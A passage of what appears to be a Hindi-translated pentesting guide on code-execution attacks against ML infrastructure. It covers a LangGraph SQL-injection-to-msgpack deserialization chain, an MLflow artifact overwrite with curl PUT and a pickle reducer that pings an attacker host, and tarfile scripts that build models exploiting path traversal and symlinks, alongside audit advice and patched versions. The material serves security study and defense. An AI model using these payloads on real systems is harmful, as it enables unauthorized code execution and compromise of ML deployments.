self.serde.loads_typed((type, checkpoint))
```

इसका अर्थ है कि `WHERE` क्लॉज़ में SQLi के ज़रिए **नकली परिणाम पंक्ति** इंजेक्ट की जा सकती है:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

अगर बाद का कोड किसी चुने गए कॉलम को पार्स, डिसेरियलाइज़, लिखता या निष्पादित करता है, तो उन कॉलमों को उनके सिंक से जोड़कर देखें। इस मामले में नकली पंक्ति SQLi को **हमलावर-नियंत्रित डिसेरियलाइज़ेशन** में बदल देती है।

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. असुरक्षित MessagePack एक्सटेंशन हुक, कोड गैजेट के बराबर होते हैं

LangGraph के `msgpack` पाथ में एक कस्टम एक्सटेंशन हुक था, जो नेस्टेड ट्यूपल को अनपैक करके यह निष्पादित करता था:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

इसलिए, `("os", "system", "id > /tmp/pwned")` के समकक्ष कुछ एन्कोड करने वाला MessagePack एक्सटेंशन ऑब्जेक्ट `os` इम्पोर्ट करता है, `system` को प्राप्त करता है और कमांड चलाता है। AI फ़्रेमवर्क की समीक्षा करते समय, **कस्टम MessagePack/JSON/pickle रिवाइवर** में डायनैमिक इम्पोर्ट, रिफ़्लेक्शन या मनमाने कॉल करने योग्य फ़ंक्शन के डिस्पैच की जाँच करें।

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. एजेंट फ़्रेमवर्क के लिए व्यावहारिक ऑडिट पैटर्न

किसी भी ऐसे उपयोगकर्ता-नियंत्रित इनपुट की समीक्षा करें जो इन तक पहुँचता है:
- स्थिति इतिहास / मेमोरी / रीप्ले / चेकपॉइंट सूचीकरण API
- संरचित फ़िल्टर बिल्डर, जो SQL या Redis क्वेरी के अंश बनाते हैं
- कस्टम डिसेरियलाइज़र (`pickle`, `msgpack`, `json` ऑब्जेक्ट हुक, YAML कंस्ट्रक्टर)
- रिकवरी पथ, जो पर्सिस्टेंस लेयर से लौटाई गई पंक्तियों पर भरोसा करते हैं

इस विशिष्ट चेन ने **SQLite** या **Redis** चेकपॉइंटर का उपयोग करने वाले स्व-होस्टेड LangGraph डिप्लॉयमेंट को प्रभावित किया, जब अविश्वसनीय उपयोगकर्ता `filter` को नियंत्रित कर सकते थे। प्रकटीकरण में बताए गए पैच किए गए संस्करण थे: `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+`, और `langgraph-checkpoint 4.0.1+`।<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>MLflow PyFunc आर्टिफ़ैक्ट को ओवरराइट करके pickle RCE

`PythonModel` से बनाया गया MLflow PyFunc, सीरियलाइज़ किए गए ऑब्जेक्ट को `python_model.pkl` के रूप में संग्रहित कर सकता है। मॉडल मेटाडेटा `mlflow.pyfunc.model` को अपने लोडर के रूप में निर्दिष्ट करता है और MLflow का कार्यान्वयन सहेजे गए Python मॉडल के लिए इसी फ़ाइलनाम का उपयोग करता है। इसलिए, आर्टिफ़ैक्ट स्टोर तक लिखने की पहुँच से किसी दूसरे एप्लिकेशन में कोड निष्पादन हो सकता है, जो बाद में मॉडल लोड करता है।<sup>[[17]](#references)[[18]](#references)</sup>

उपयोगी चेन है **आर्टिफ़ैक्ट लिखने की अनुमति → pickle बदलना → इन्फ़रेंस उपभोक्ता से उसे दोबारा लोड करवाना**। प्रॉक्सी किए गए `mlflow-artifacts:/...` रूट वाले प्रयोग के लिए, प्रयोग, रन और मॉडल का आर्टिफ़ैक्ट पथ पता करें। ट्रैकिंग सर्वर `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>` पर `GET` और `PUT` उपलब्ध कराता है।<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

एक न्यूनतम reducer, उपभोक्ता द्वारा आर्टिफ़ैक्ट को unpickle करते ही कमांड चला सकता है। `MLmodel` में घोषित Python संस्करण से पेलोड बनाने पर संगतता संबंधी समस्याओं से बचा जा सकता है।<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

वह ऑपरेशन शुरू करें जो **मौजूदा मॉडल लोड करता है**, जैसे भविष्यवाणी, स्कोरिंग या डिप्लॉयमेंट। पहले दोबारा ट्रेन न करें, क्योंकि ट्रेनिंग दुर्भावनापूर्ण आर्टिफ़ैक्ट को नए मॉडल से बदल सकती है। एप्लिकेशन की त्रुटि शोषण की पुष्टि को खारिज नहीं करती: reducer, उपयोगी मॉडल के बजाय कमांड का पूर्णांक एग्ज़िट स्टेटस लौटाता है। पहले ICMP या HTTP कॉलबैक जैसे दिखाई देने वाले साइड इफ़ेक्ट से शुरुआत करें, फिर उसे अंतिम पेलोड से बदलें।<sup>[[20]](#references)</sup>

आकलन के दौरान, रन बनाने की अनुमति और किसी दूसरे रन से जुड़े आर्टिफ़ैक्ट ओवरराइट करने की अनुमति में अंतर करें। प्रमाणीकरण और प्रति-रन अपडेट अनुमतियों की समीक्षा करें, `python_model.pkl` में अप्रत्याशित बदलावों की जाँच करें, और मॉडल की उत्पत्ति तथा अखंडता को निष्पादन सीमा का हिस्सा मानें। वर्तमान MLflow कोड `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` सेट करने का भी समर्थन करता है और cloudpickle डेटा लोड करने के बजाय कोड से बने मॉडल आर्टिफ़ैक्ट की अनुशंसा करता है।<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>उजागर मॉडल सर्वर और ML इन्फ़्रास्ट्रक्चर

दुर्भावनापूर्ण मॉडल लोड करना, ML इन्फ़्रास्ट्रक्चर पर कोड चलाने का एकमात्र तरीका नहीं है। जॉब सबमिशन API, कोड-वैलिडेशन एंडपॉइंट और स्व-होस्टेड AI सेवाओं से मॉडल रजिस्ट्री पुल, किसी भी मॉडल फ़ाइल के बिना कोड निष्पादन का कारण बन सकते हैं। [उजागर स्व-होस्टेड AI सेवाएँ](AI-Exposed-Self-Hosted-AI-Services.md) देखें।

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>मॉडल से पाथ ट्रैवर्सल तक

[**इस ब्लॉग पोस्ट**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties) में टिप्पणी के अनुसार, विभिन्न AI फ़्रेमवर्क द्वारा उपयोग किए जाने वाले अधिकांश मॉडल फ़ॉर्मैट आर्काइव पर आधारित हैं, आमतौर पर `.zip`। इसलिए, पाथ ट्रैवर्सल हमले करने के लिए इन फ़ॉर्मैट का दुरुपयोग करना संभव हो सकता है, जिससे उस सिस्टम से मनमानी फ़ाइलें पढ़ी जा सकती हैं जहाँ मॉडल लोड किया गया है।<sup>[[16]](#references)</sup>

उदाहरण के लिए, नीचे दिए गए कोड से आप ऐसा मॉडल बना सकते हैं जो लोड होने पर `/tmp` डायरेक्टरी में एक फ़ाइल बनाएगा:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

या, नीचे दिए गए कोड से आप ऐसा मॉडल बना सकते हैं जो लोड होने पर `/tmp` डायरेक्टरी का सिम्लिंक बनाएगा:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>गहराई से जानकारी: Keras .keras डीसीरियलाइज़ेशन और गैजेट की खोज

.keras की आंतरिक कार्यप्रणाली, Lambda-लेयर RCE, ≤ 3.8 में मनमाने इंपोर्ट की समस्या और फ़िक्स के बाद allowlist के भीतर गैजेट की खोज पर केंद्रित मार्गदर्शिका के लिए, देखें:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [OffSec ब्लॉग – "CVE-2024-12029 – InvokeAI में अविश्वसनीय डेटा का डीसीरियलाइज़ेशन"](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [InvokeAI पैच कमिट 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Rapid7 Metasploit मॉड्यूल का दस्तावेज़ीकरण](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – torch.load के लिए सुरक्षा संबंधी विचार](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [ZDI ब्लॉग – CVE-2025-23298 NVIDIA Merlin में रिमोट कोड एक्ज़ीक्यूशन हासिल करना](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [ZDI सलाह: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Transformers4Rec पैच कमिट b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [पैच से पहले का असुरक्षित लोडर (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [दुर्भावनापूर्ण चेकपॉइंट PoC (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [पैच के बाद का लोडर (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [हगिंग फ़ेस ट्रांसफ़ॉर्मर्स](https://github.com/huggingface/transformers)
- [12] [Unit 42 – आधुनिक AI/ML फ़ॉर्मैट और लाइब्रेरी के साथ रिमोट कोड एक्ज़ीक्यूशन](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Hydra instantiate दस्तावेज़](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Hydra ब्लॉक-लिस्ट कमिट (RCE के बारे में चेतावनी)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – SQLi से RCE तक: LangGraph के Checkpointer का शोषण](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [आर्काइव स्लिप बग को उच्च-मूल्य वाले AI/ML बाउंटी में बदलना](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Snyk सलाह और PyFunc प्रूफ़ ऑफ़ कॉन्सेप्ट – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [MLflow स्रोत – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – आर्टिफ़ैक्ट डाउनलोड और अपलोड एंडपॉइंट](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: स्मार्टहायर](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Binarly MLTracer स्टैटिक-स्कैनर से बचाव वर्गीकरण](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – MLTracer के साथ दुर्भावनापूर्ण मॉडल का पता लगाना](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [PyTorch स्टोरेज `_load_from_bytes` कार्यान्वयन](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [CPython pickle `find_class` संगतता मैपिंग](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [CPython `_compat_pickle` इंपोर्ट मैपिंग](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [PyTorch torch.load API](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Nginx HTTP एक्सेस मॉड्यूल: पहले मेल खाने वाले अनुमति/अस्वीकृति नियम](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
